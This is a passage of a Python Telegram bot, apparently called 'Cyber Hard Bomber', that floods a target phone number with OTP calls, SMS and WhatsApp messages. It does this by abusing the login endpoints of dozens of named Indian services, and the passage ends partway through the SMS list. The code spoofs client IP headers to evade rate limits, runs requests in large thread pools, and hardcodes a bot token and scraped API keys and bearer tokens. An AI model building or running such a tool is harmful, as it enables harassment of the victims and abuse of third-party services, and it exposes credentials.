#!/usr/bin/env python3
"""
⚡ Cʏʙᴇʀ Hᴀʀᴅ Bᴏᴍʙᴇʀ — Fʀᴇᴇ Uɴʟɪᴍɪᴛᴇᴅ Pʀᴇᴍɪᴜᴍ UI Eᴅɪᴛɪᴏɴ
100+ APIs (Untouched) | Call + SMS + WhatsApp + Mix + Bulk Mix
No Inline Keyboards | Colourful Reply Keyboard Theme (api_kwargs style + make_colored_btn + THEAM_DB)
Small Caps Text Style (Sᴇʀᴠᴇʀ) | Live Typing Style Messages | 100% Free
"""

import telebot
from telebot import types
import requests
import threading
import time
import random
import uuid
import re
import html
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import json
from collections import defaultdict
import hashlib
import os

# ============================================================
# CONFIG — Bot Token + Speed Settings (Original Preserved)
# ============================================================
API_TOKEN = os.environ.get("BOT_TOKEN", "9266560100:AAHMUleN6U_tj4E82uMxU--9yMC0bubozX4")
if not API_TOKEN:
    try:
        from config_token import TOKEN as API_TOKEN
    except ImportError:
        API_TOKEN = "9266560100:AAHMUleN6U_tj4E82uMxU--9yMC0bubozX4"

MAX_WORKERS = 25
SMS_MAX_WORKERS = 40
DELAY_BETWEEN_ROUNDS = 0.5
SMS_DELAY_BETWEEN_ROUNDS = 0.2
SMS_DOUBLE_FIRE = False
SMS_AUTO_RETRY = True

IMPORTANT_CALL_INTERVAL = 5
IMPORTANT_5S_INTERVAL = 5

# ============================================================
# SMALL CAPS TEXT STYLE ENGINE (Sᴇʀᴠᴇʀ Style)
# ============================================================
SMALL_CAPS_TABLE = str.maketrans(
    "abcdefghijklmnopqrstuvwxyz",
    "ᴀʙᴄᴅᴇғɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢ",
)


def sc(text):
    """Convert text to Sᴇʀᴠᴇʀ Small Caps style (keeps capitals, numbers, emojis)."""
    return str(text).translate(SMALL_CAPS_TABLE)


# ============================================================
# BOT BRANDING & LIVE TYPING CONFIG
# ============================================================
LIVE_TYPING_ENABLED = True
LIVE_TYPING_DELAY = 0.28
BOT_BRAND_RAW = "Cyber Hard Bomber"
BOT_BRAND_NAME = sc(BOT_BRAND_RAW)           # Cʏʙᴇʀ Hᴀʀᴅ Bᴏᴍʙᴇʀ
BOT_VERSION = sc("v5.0 Free Edition")        # ᴠ5.0 Fʀᴇᴇ Eᴅɪᴛɪᴏɴ

# ============================================================
# ADMIN CONFIG
# ============================================================
ADMIN_IDS = [8226110828]
ADMIN_DB_PATH = "admin_db.json"

# ============================================================
# CHANNEL CONFIG
# ============================================================
REQUIRED_CHANNEL = ""
CHANNEL_LINK = ""
WELCOME_IMAGE = ""

bot = telebot.TeleBot(API_TOKEN, parse_mode="HTML")


# ============================================================
# COLOURFUL BUTTON THEME ENGINE (THEAM_DB + make_colored_btn)
# Uses api_kwargs={"style": "danger" | "primary" | "success"}
# ============================================================
DEFAULT_THEAM = "cyber_hard"

THEAM_DB = {
    "cyber_hard": {
        "title": sc("Cyber Hard"),
        "mix": "danger",
        "bulk_mix": "danger",
        "call": "primary",
        "sms": "success",
        "whatsapp": "success",
        "status": "primary",
        "profile": "primary",
        "guide": "primary",
        "theme": "primary",
        "stop": "danger",
        "refresh": "primary",
        "new_attack": "success",
        "verify": "success",
        "main_menu": "primary",
        "admin": "danger",
        "admin_primary": "primary",
        "admin_success": "success",
        "admin_danger": "danger",
    },
    "emerald_matrix": {
        "title": sc("Emerald Matrix"),
        "mix": "success",
        "bulk_mix": "danger",
        "call": "success",
        "sms": "success",
        "whatsapp": "primary",
        "status": "primary",
        "profile": "success",
        "guide": "primary",
        "theme": "success",
        "stop": "danger",
        "refresh": "success",
        "new_attack": "success",
        "verify": "success",
        "main_menu": "success",
        "admin": "primary",
        "admin_primary": "primary",
        "admin_success": "success",
        "admin_danger": "danger",
    },
    "crimson_overdrive": {
        "title": sc("Crimson Overdrive"),
        "mix": "danger",
        "bulk_mix": "danger",
        "call": "danger",
        "sms": "danger",
        "whatsapp": "danger",
        "status": "primary",
        "profile": "primary",
        "guide": "primary",
        "theme": "success",
        "stop": "danger",
        "refresh": "primary",
        "new_attack": "success",
        "verify": "success",
        "main_menu": "primary",
        "admin": "danger",
        "admin_primary": "primary",
        "admin_success": "success",
        "admin_danger": "danger",
    },
    "ocean_prime": {
        "title": sc("Ocean Prime"),
        "mix": "primary",
        "bulk_mix": "primary",
        "call": "primary",
        "sms": "primary",
        "whatsapp": "success",
        "status": "primary",
        "profile": "primary",
        "guide": "primary",
        "theme": "primary",
        "stop": "danger",
        "refresh": "primary",
        "new_attack": "success",
        "verify": "success",
        "main_menu": "primary",
        "admin": "danger",
        "admin_primary": "primary",
        "admin_success": "success",
        "admin_danger": "danger",
    },
}

VALID_BUTTON_STYLES = {"danger", "primary", "success"}


class ColoredKeyboardButton(types.KeyboardButton):
    """
    Reply KeyboardButton that cleanly supports api_kwargs={"style": "danger"|"primary"|"success"}
    for Telegram Bot API coloured buttons inside pyTelegramBotAPI.
    """
    def __init__(self, text, api_kwargs=None, **kwargs):
        self.api_kwargs = dict(api_kwargs or {})
        super().__init__(text=text, **kwargs)

    def to_dict(self):
        data = super().to_dict()
        for k, v in self.api_kwargs.items():
            if v is not None:
                data[k] = v
        return data


def make_colored_btn(text, style=None, role=None, user_id=None, **kwargs):
    """
    Build a coloured Reply KeyboardButton using api_kwargs={"style": ...}
    and THEAM_DB theme mapping.
    """
    resolved_style = style
    if not resolved_style and role:
        theme_key = admin_db.get_user_theme(user_id) if user_id is not None else DEFAULT_THEAM
        theme_map = THEAM_DB.get(theme_key, THEAM_DB[DEFAULT_THEAM])
        resolved_style = theme_map.get(role, "primary")

    if resolved_style not in VALID_BUTTON_STYLES:
        resolved_style = "primary"

    return ColoredKeyboardButton(
        text=text,
        api_kwargs={"style": resolved_style},
        **kwargs,
    )


# ============================================================
# BUTTON LABELS (ALL SMALL CAPS — Sᴇʀᴠᴇʀ STYLE)
# ============================================================
BTN_MIX = f"🔥 {sc('Ultra Mix')}"
BTN_BULK_MIX = f"💥 {sc('Bulk Mix')}"
BTN_CALL = f"📞 {sc('Call')}"
BTN_SMS = f"💬 {sc('Sms')}"
BTN_WHATSAPP = f"📱 {sc('WhatsApp')}"
BTN_STATUS = f"📊 {sc('Live Status')}"
BTN_PROFILE = f"👤 {sc('Profile')}"
BTN_THEME = f"🎨 {sc('Theme')}"
BTN_GUIDE = f"❓ {sc('Guide')}"
BTN_STOP = f"🛑 {sc('Stop')}"
BTN_STOP_NOW = f"🛑 {sc('Stop Now')}"
BTN_REFRESH = f"🔄 {sc('Refresh Live')}"
BTN_NEW_ATTACK = f"🚀 {sc('New Attack')}"
BTN_MAIN_MENU = f"🏠 {sc('Main Menu')}"
BTN_VERIFY = f"✅ {sc('I Joined • Verify')}"
BTN_ADMIN = f"⚙️ {sc('Admin Panel')}"

# Theme selector button labels
BTN_TH_CYBER = f"🔥 {sc('Cyber Hard')}"
BTN_TH_EMERALD = f"💚 {sc('Emerald Matrix')}"
BTN_TH_CRIMSON = f"🩸 {sc('Crimson Overdrive')}"
BTN_TH_OCEAN = f"💙 {sc('Ocean Prime')}"

THEME_BTN_MAP = {
    BTN_TH_CYBER: "cyber_hard",
    BTN_TH_EMERALD: "emerald_matrix",
    BTN_TH_CRIMSON: "crimson_overdrive",
    BTN_TH_OCEAN: "ocean_prime",
}

# Admin Reply Keyboard button labels
BTN_ADM_USERS = f"👥 {sc('Users')}"
BTN_ADM_STATS = f"📊 {sc('Global Stats')}"
BTN_ADM_BROADCAST = f"📢 {sc('Broadcast')}"
BTN_ADM_STOPALL = f"🛑 {sc('Stop All')}"
BTN_ADM_ADDADMIN = f"➕ {sc('Add Admin')}"
BTN_ADM_REMADMIN = f"➖ {sc('Remove Admin')}"
BTN_ADM_BAN = f"🚫 {sc('Ban User')}"
BTN_ADM_UNBAN = f"✅ {sc('Unban User')}"
BTN_ADM_APICHECK = f"📡 {sc('Api Health')}"
BTN_ADM_ADDAPI = f"➕ {sc('Add Api')}"
BTN_ADM_REMAPI = f"➖ {sc('Remove Api')}"


# ============================================================
# PREMIUM UI & LIVE TYPING ENGINE
# ============================================================
SPINNER_FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]


def esc(text):
    """Safely escape text for HTML parse mode."""
    return html.escape(str(text or ""))


def make_progress_bar(percent, length=16):
    """Render sleek premium neon-style progress bar."""
    pct = max(0.0, min(100.0, float(percent)))
    filled = int(round(length * pct / 100.0))
    return "▰" * filled + "▱" * (length - filled)


def send_typing(chat_id, pause=0.25):
    """Trigger Telegram native 'typing...' indicator."""
    try:
        bot.send_chat_action(chat_id, "typing")
        if pause > 0:
            time.sleep(pause)
    except Exception:
        pass


def live_type_send(chat_id, frames, final_text, reply_markup=None, delay=LIVE_TYPING_DELAY):
    """
    Send a live typing-style animated message compatible with ReplyKeyboardMarkup:
    1. Shows Telegram 'typing...' action
    2. Sends frame[0] WITH the coloured ReplyKeyboardMarkup immediately
    3. Animates intermediate frames & final text via edit_message_text (no inline keyboard needed)
    """
    send_typing(chat_id, pause=0.22 if LIVE_TYPING_ENABLED else 0)

    if not LIVE_TYPING_ENABLED or not frames:
        return bot.send_message(chat_id, final_text, parse_mode="HTML", reply_markup=reply_markup)

    sent_msg = None
    try:
        sent_msg = bot.send_message(chat_id, frames[0], parse_mode="HTML", reply_markup=reply_markup)
        for frame in frames[1:]:
            time.sleep(delay)
            try:
                bot.send_chat_action(chat_id, "typing")
            except Exception:
                pass
            try:
                bot.edit_message_text(frame, chat_id, sent_msg.message_id, parse_mode="HTML")
            except Exception:
                pass

        time.sleep(delay)
        try:
            bot.edit_message_text(final_text, chat_id, sent_msg.message_id, parse_mode="HTML")
            return sent_msg
        except Exception:
            return bot.send_message(chat_id, final_text, parse_mode="HTML", reply_markup=reply_markup)
    except Exception:
        return bot.send_message(chat_id, final_text, parse_mode="HTML", reply_markup=reply_markup)


def live_type_lines(chat_id, header, lines, footer="", reply_markup=None, delay=LIVE_TYPING_DELAY):
    """Build progressive line-by-line live typing frames with blinking cursor '▌'."""
    frames = []
    acc = []
    for line in lines:
        acc.append(line)
        body = "\n".join(acc)
        frames.append(f"{header}\n<blockquote>{body} ▌</blockquote>")
    full_body = "\n".join(lines)
    final_text = f"{header}\n<blockquote>{full_body}</blockquote>"
    if footer:
        final_text += f"\n{footer}"
    return live_type_send(chat_id, frames, final_text, reply_markup=reply_markup, delay=delay)


def get_channel_url():
    if CHANNEL_LINK:
        return CHANNEL_LINK
    if REQUIRED_CHANNEL:
        return f"https://t.me/{REQUIRED_CHANNEL.lstrip('@')}"
    return ""


# ============================================================
# ADMIN DATABASE (100% Free Mode + Theme Persistence)
# ============================================================
class AdminDB:
    def __init__(self, db_path=ADMIN_DB_PATH):
        self.db_path = db_path
        self.lock = threading.Lock()
        self.data = self._load()

    def _load(self):
        try:
            with open(self.db_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
                data.setdefault("users", {})
                data.setdefault("banned", [])
                data.setdefault("admins", [])
                data.setdefault("broadcasts", 0)
                data.setdefault("total_bombs", 0)
                data.setdefault("verified", [])
                data.setdefault("api_stats", {})
                data.setdefault("themes", {})
                return data
        except (FileNotFoundError, json.JSONDecodeError):
            return {
                "users": {},
                "banned": [],
                "admins": [],
                "broadcasts": 0,
                "total_bombs": 0,
                "verified": [],
                "api_stats": {},
                "themes": {},
            }

    def _save(self):
        with open(self.db_path, "w", encoding="utf-8") as f:
            json.dump(self.data, f, indent=2)

    def get_user_theme(self, user_id):
        with self.lock:
            t = self.data.get("themes", {}).get(str(user_id), DEFAULT_THEAM)
            return t if t in THEAM_DB else DEFAULT_THEAM

    def set_user_theme(self, user_id, theme_key):
        if theme_key not in THEAM_DB:
            return False
        with self.lock:
            self.data.setdefault("themes", {})[str(user_id)] = theme_key
            self._save()
            return True

    def register_user(self, user_id, username):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data["users"]:
                self.data["users"][uid] = {
                    "username": username or "Unknown",
                    "first_seen": datetime.now().isoformat(),
                    "phone": "N/A",
                    "total_sessions": 0,
                    "total_hits": 0,
                    "total_ok": 0,
                    "total_fail": 0,
                    "total_rounds": 0,
                    "modes_used": [],
                    "last_active": datetime.now().isoformat(),
                    "last_phone": "N/A",
                    "last_mode": "-",
                }
            else:
                self.data["users"][uid]["username"] = username or self.data["users"][uid].get("username", "Unknown")
                self.data["users"][uid]["last_active"] = datetime.now().isoformat()
            self._save()

    def track_user(self, user_id, username, phone, mode):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data["users"]:
                self.data["users"][uid] = {
                    "username": username or "Unknown",
                    "first_seen": datetime.now().isoformat(),
                    "phone": phone,
                    "total_sessions": 0,
                    "total_hits": 0,
                    "total_ok": 0,
                    "total_fail": 0,
                    "total_rounds": 0,
                    "modes_used": [],
                    "last_active": datetime.now().isoformat(),
                    "last_phone": phone,
                    "last_mode": mode,
                }
            u = self.data["users"][uid]
            u["last_active"] = datetime.now().isoformat()
            u["last_phone"] = phone
            u["last_mode"] = mode
            u["total_sessions"] = u.get("total_sessions", 0) + 1
            modes = u.setdefault("modes_used", [])
            if mode not in modes:
                modes.append(mode)
            u["username"] = username or u.get("username", "Unknown")
            self._save()

    def update_stats(self, user_id, ok, fail, rounds, total):
        with self.lock:
            uid = str(user_id)
            if uid in self.data["users"]:
                u = self.data["users"][uid]
                u["total_hits"] = u.get("total_hits", 0) + total
                u["total_ok"] = u.get("total_ok", 0) + ok
                u["total_fail"] = u.get("total_fail", 0) + fail
                u["total_rounds"] = u.get("total_rounds", 0) + rounds
                u["last_active"] = datetime.now().isoformat()
                self.data["total_bombs"] = self.data.get("total_bombs", 0) + total
                self._save()

    def get_user(self, user_id):
        with self.lock:
            return dict(self.data["users"].get(str(user_id), {}))

    def is_banned(self, user_id):
        with self.lock:
            return str(user_id) in self.data.get("banned", [])

    def is_admin(self, user_id):
        with self.lock:
            return str(user_id) in self.data.get("admins", []) or user_id in ADMIN_IDS

    def ban_user(self, user_id, admin_id):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data["banned"]:
                self.data["banned"].append(uid)
                self.data.setdefault("ban_log", []).append({
                    "user_id": uid,
                    "admin_id": admin_id,
                    "action": "ban",
                    "time": datetime.now().isoformat(),
                })
                self._save()
                return True
            return False

    def unban_user(self, user_id, admin_id):
        with self.lock:
            uid = str(user_id)
            if uid in self.data["banned"]:
                self.data["banned"].remove(uid)
                self.data.setdefault("ban_log", []).append({
                    "user_id": uid,
                    "admin_id": admin_id,
                    "action": "unban",
                    "time": datetime.now().isoformat(),
                })
                self._save()
                return True
            return False

    def add_admin(self, user_id, added_by):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data["admins"]:
                self.data["admins"].append(uid)
                self._save()
                return True
            return False

    def remove_admin(self, user_id):
        with self.lock:
            uid = str(user_id)
            if uid in self.data["admins"]:
                self.data["admins"].remove(uid)
                self._save()
                return True
            return False

    def get_all_users(self):
        with self.lock:
            return dict(self.data["users"])

    def get_user_count(self):
        with self.lock:
            return len(self.data["users"])

    def get_banned_count(self):
        with self.lock:
            return len(self.data.get("banned", []))

    def get_total_bombs(self):
        with self.lock:
            return self.data.get("total_bombs", 0)

    def verify_user(self, user_id):
        with self.lock:
            uid = str(user_id)
            if uid not in self.data.get("verified", []):
                self.data.setdefault("verified", []).append(uid)
                self._save()
                return True
            return False

    def is_verified(self, user_id):
        with self.lock:
            return str(user_id) in self.data.get("verified", [])

    def update_api_stats(self, api_name, success):
        with self.lock:
            stats = self.data.setdefault("api_stats", {})
            if api_name not in stats:
                stats[api_name] = {"success": 0, "fail": 0}
            if success:
                stats[api_name]["success"] += 1
            else:
                stats[api_name]["fail"] += 1
            self._save()

    def get_api_stats(self):
        with self.lock:
            return dict(self.data.get("api_stats", {}))


admin_db = AdminDB()

# ============================================================
# API CONFIG
# ============================================================
class ApiConfig:
    def __init__(self, name, url, method="GET", headers=None, body=None, category="sms", delay_ms=0):
        self.name = name
        self.url = url
        self.method = method
        self.headers = headers or {"User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"}
        self.body = body
        self.category = category
        self.delay_ms = delay_ms

    def build_request(self, phone, duration=3):
        ts = str(int(time.time() * 1000))
        rand_id = uuid.uuid4().hex[:8]
        uid = uuid.uuid4().hex
        md5 = uid.replace("-", "")[:32]
        random_pan = random.choice(["ABCDE1234F", "GDODJ5434B", "GSISB5468H", "HSOSN5464B",
                                     "FUOUR2389B", "VUJVU5675H", "TSISV5434B"])

        final_url = self.url
        for key, val in [("{phone}", phone), ("{number}", phone), ("{duration}", str(duration)),
                         ("{timestamp}", ts), ("{random_md5}", md5), ("{uuid}", uid),
                         ("{random_id}", rand_id), ("{random_pan}", random_pan)]:
            final_url = final_url.replace(key, val)

        headers = dict(self.headers)
        if "X-Forwarded-For" not in headers and "Client-IP" not in headers:
            spoof = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            headers["X-Forwarded-For"] = spoof
            headers["Client-IP"] = spoof

        body = self.body
        if body:
            for key, val in [("{phone}", phone), ("{number}", phone), ("{duration}", str(duration)),
                             ("{timestamp}", ts), ("{random_md5}", md5), ("{uuid}", uid),
                             ("{random_id}", rand_id), ("{random_pan}", random_pan)]:
                body = body.replace(key, val)

        return final_url, headers, body

# ============================================================
# ALL APIs
# ============================================================
def get_all_apis():
    apis = []

    # ====== CALL APIs ======
    call_apis = [
        ApiConfig("TataCapital_Call", "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","isOtpViaCallAtLogin":"true"}', "call"),
        ApiConfig("1MG_Call", "https://www.1mg.com/auth_api/v6/create_token", "POST",
                  {"Content-Type": "application/json"}, '{"number":"{phone}","otp_on_call":true}', "call"),
        ApiConfig("Swiggy_Call", "https://profile.swiggy.com/api/v3/app/request_call_verification", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("Swiggy_Call_Verification", "https://profile.swiggy.com/api/v3/app/request_call_verification", "POST",
                  {"Content-Type": "application/json; charset=utf-8"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("Myntra_Call", "https://www.myntra.com/gw/mobile-auth/otp/generate", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("Flipkart_Call", "https://2.rome.api.flipkart.com/api/4/user/otp/generate", "POST",
                  {"Content-Type": "application/json"}, '{"mobileNumber":"{phone}"}', "call"),
        ApiConfig("Paytm_Call", "https://accounts.paytm.com/signin/otp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","loginData":"LOGIN_USING_PHONE"}', "call"),
        ApiConfig("Zomato_Call", "https://www.zomato.com/php/asyncLogin.php", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"}, "phone={phone}", "call"),
        ApiConfig("MakeMyTrip_Call", "https://www.makemytrip.com/api/umbrella/otp", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("Uber_Call", "https://auth.uber.com/v2/otp", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("BigBasket_Call", "https://www.bigbasket.com/bb-oauth/api/v2.0/otp/generate/", "POST",
                  {"Content-Type": "application/json"}, '{"mobile_number":"{phone}"}', "call"),
        ApiConfig("PhonePe_Call", "https://www.phonepe.com/api/v2/otp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}"}', "call"),
        ApiConfig("OYO_Call", "https://api.oyoroomscrm.com/api/v2/user/send_otp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}"}', "call"),
        ApiConfig("Rapido_Call", "https://rapido.bike/api/v2/otp/generate", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("BookMyShow_Call", "https://in.bmscdn.com/mjson/User/SendOTP", "POST",
                  {"Content-Type": "application/json"}, '{"mobileNo":"{phone}"}', "call"),
        ApiConfig("Meesho_Call", "https://api.meesho.com/v2/auth/send_otp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}"}', "call"),
        ApiConfig("Snapdeal_Call", "https://www.snapdeal.com/authenticate", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
        ApiConfig("Croma_Call", "https://api.croma.com/otp/generate", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}"}', "call"),
        ApiConfig("Call_Bomber", "https://call-bomber-50k3t8a6r.vercel.app/bomb?number={phone}", "GET",
                  {}, None, "call"),
        ApiConfig("Jio_Call", "https://www.jio.com/api/jio-login-service/login/sendOtp", "POST",
                  {"Content-Type": "application/json"}, '{"mobileNumber":"{phone}","loginFlowType":"MOBILE","alternateNumber":""}', "call"),
        ApiConfig("MagicPin_Call", "https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/", "POST",
                  {"Content-Type": "application/json", "auth-secret-key": "kQLMCQBrfevxhzuPpFWT",
                   "origin": "https://magicpin.in", "x-requested-with": "mark.via.gp",
                   "referer": "https://magicpin.in/"}, 
                  '{"phoneNumber":"91{phone}","authMethod":"call","token":""}', "call"),
        ApiConfig("Astroyogi_Call", "https://comm.astroyogi.com/api/OtpComm/SendOtp", "POST",
                  {"Content-Type": "application/json", "Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzgwMTY4NDY1LCJleHAiOjE3ODc5NDQ0NjV9."},
                  '{"phoneCode":"91","countryCode":"IN","mobileNumber":"{phone}","platform":"Web","IpAddress":"117.225.1.174","requestType":"call","countryCodeByHeader":"IN"}', "call"),
        ApiConfig("Refyne_Call", "https://prod-api.refyne.co.in/auth/v3/send-otp", "POST",
                  {"Content-Type": "application/json"}, '{"channel":"IVR","recipient":"{phone}"}', "call"),
        ApiConfig("SonyLiv_Call", "https://apiv2.sonyliv.com/AGL/2.8/A/ENG/MWEB/IN/UP/CREATEOTP-V2", "POST",
                  {"Content-Type": "application/json", "app_version": "3.8.3"},
                  '{"mobileNumber":"{phone}","smsType":"Voice","channelPartnerID":"MSMIND","country":"IN","timestamp":"{timestamp}","otpSize":4,"isMobileMandatory":true,"loginType":"REGISTERORSIGNIN"}', "call"),
        ApiConfig("Snitch_Call", "https://www.snitch.com/api/auth/resend-otp?mode=voice", "POST",
                  {"Content-Type": "application/json", "X-CAP-Token": "015a4adb4fcebceb:dcd8d06bbd9311f025af80eaeeb8e0"},
                  '{"mobile_number":"+91{phone}"}', "call"),
        ApiConfig("Ixigo_Call", "https://www.ixigo.com/api/v4/oauth/dual/mobile/send-otp", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"},
                  'token=0732ff21f3263cee48320831c049192e22ffa805b4ca14add9c963945e4de6dde05739779f718e1fe35faa7297ac035389752adfda0548baf249b0d9fdc6a05f&sixDigitOTP=true&prefix=%2B91&phone={phone}&resendOnCall=true', "call"),
        ApiConfig("Hotstar_Call", "https://web.hotstar.com/api/internal/bff/v2/pages/1/spaces/1/widgets/8?action=resendOtp", "POST",
                  {"Content-Type": "application/json", "x-hs-platform": "mweb", "x-country-code": "in"},
                  '{"body":{"@type":"type.googleapis.com/feature.login.InitiatePhoneLoginRequest","phone_number":"{phone}","initiate_by":1,"recaptcha_token":"","source":0}}', "call"),
    ]
    apis.extend(call_apis)

    # ====== WHATSAPP APIs ======
    whatsapp_apis = [
        ApiConfig("KPN_WhatsApp", "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB", "POST",
                  {"Content-Type": "application/json"}, '{"phone_number":{"number":"{phone}","country_code":"+91"}}', "whatsapp"),
        ApiConfig("EkaCare_WhatsApp", "https://auth.eka.care/auth/init", "POST",
                  {"Content-Type": "application/json"}, '{"payload":{"allowWhatsapp":true,"mobile":"+91{phone}"},"type":"mobile"}', "whatsapp"),
        ApiConfig("MamaEarth_WA", "https://auth.mamaearth.in/v1/auth/initiate-signup", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "whatsapp"),
        ApiConfig("Havells_WA", "https://havells.com/otplogin/account/otploginpost/", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"}, "form_key=GvFYqgGVWCkuLoNT&mobile_number={phone}&is_whatsapp_promo=on", "whatsapp"),
        ApiConfig("HeroFinCorp_WA", "https://loans.apps.herofincorp.com/api/generateOtp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","terms":true,"whatsapp":true}', "whatsapp"),
        ApiConfig("Astroyogi_WA", "https://comm.astroyogi.com/api/OtpComm/SendOtp", "POST",
                  {"Content-Type": "application/json", "Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzgwMTY4NDY1LCJleHAiOjE3ODc5NDQ0NjV9."},
                  '{"phoneCode":"91","countryCode":"IN","mobileNumber":"{phone}","platform":"Web","IpAddress":"117.225.1.174","requestType":"whatsapp","countryCodeByHeader":"IN"}', "whatsapp"),
        ApiConfig("Refyne_WA", "https://prod-api.refyne.co.in/auth/v3/send-otp", "POST",
                  {"Content-Type": "application/json"}, '{"channel":"WHATSAPP","recipient":"{phone}"}', "whatsapp"),
        ApiConfig("MakeMyTrip_WA", "https://mapi.makemytrip.com/ext/web/pwa/send/token/SIGNUP_OTP?region=in&language=eng&currency=inr", "POST",
                  {"Content-Type": "application/json", "vid": "{uuid}", "tid": "{uuid}", "deviceid": "{uuid}", "region": "in", "language": "eng", "currency": "inr"},
                  '{"loginId":"{phone}","type":6,"isEncoded":false,"channel":["MOBILE","WHATSAPP"],"appHashKey":"@www.makemytrip.com #","countryCode":"91"}', "whatsapp"),
        ApiConfig("Housing_WA", "https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API", "POST",
                  {"Content-Type": "application/json", "phoenix-api-name": "LOGIN_SEND_OTP_API", "app-name": "mobile_web_buyer"},
                  '{"query":"mutation($email:String,$phone:String,$otpLength:Int,$userAgent:String,$method:String,$preference:String,$channel:String){sendOtp(phone:$phone,email:$email,otpLength:$otpLength,userAgent:$userAgent,method:$method,preference:$preference,channel:$channel){success message}}","variables":{"phone":"{phone}","userAgent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Chrome/150.0.0.0 Mobile Safari/537.36","otpLength":4,"preference":"whatsapp"}}', "whatsapp"),
        ApiConfig("HERE_WA", "https://app-api.here.co.in/users/v1/customer-portal/send-otp-for-portal", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}","countryCodeId":"b43569eb-6798-43fb-8d27-47d55d7c544b","source":"whatsapp"}', "whatsapp"),
        ApiConfig("VisitApp_WA", "https://api.getvisitapp.com/v3/new-auth/login-phone", "POST",
                  {"Content-Type": "application/json"}, '{"channel":"whatsapp","resend":true,"countryCode":91,"phone":"{phone}","platform":"WEB"}', "whatsapp"),
        ApiConfig("RegistaniaChar_WA", "https://admin.registaniachar.com/api/whatsapp/send-otp", "POST",
                  {"Content-Type": "application/json", "X-Signature": "6d31a2232ee5ec6e868d2eade30e657ddce8f6ff4b417818313feef6a220a553"},
                  '{"phone":"{phone}"}', "whatsapp"),
        ApiConfig("MuscleBlaze_WA", "https://www.muscleblaze.com/veronica/user/validate/whatsapp/9/{phone}/signup?plt=2&st=9", "GET",
                  {"HKAUTH": "396144437|9l7fQT5m5HJtTrXqRZiWdQ==", "pageuri": "/", "st": "9", "plt": "2"}, None, "whatsapp"),
    ]
    apis.extend(whatsapp_apis)

    # ====== SMS APIs ======
    sms_apis = [
        ApiConfig("Lenskart", "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "POST",
                  {"Content-Type": "application/json"}, '{"phoneCode":"+91","telephone":"{phone}"}'),
        ApiConfig("NoBroker", "https://www.nobroker.in/api/v3/account/otp/send", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"}, "phone={phone}&countryCode=IN"),
        ApiConfig("PharmEasy", "https://pharmeasy.in/api/v2/auth/send-otp", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}"}'),
        ApiConfig("Wakefit", "https://api.wakefit.co/api/consumer-sms-otp/", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}'),
        ApiConfig("Meru", "https://merucabapp.com/api/otp/generate", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"}, "mobile_number={phone}"),
        ApiConfig("Doubtnut", "https://api.doubtnut.com/v4/student/login", "POST",
                  {"Content-Type": "application/json"}, '{"phone_number":"{phone}","language":"en"}'),
        ApiConfig("ShipRocket", "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "POST",
                  {"Content-Type": "application/json"}, '{"mobileNumber":"{phone}"}'),
        ApiConfig("Servetel", "https://api.servetel.in/v1/auth/otp", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded"}, "mobile_number={phone}"),
        ApiConfig("Snitch", "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2", "POST",
                  {"Content-Type": "application/json"}, '{"mobile_number":"+91{phone}"}'),
        ApiConfig("Housing", "https://login.housing.com/api/v2/send-otp", "POST",
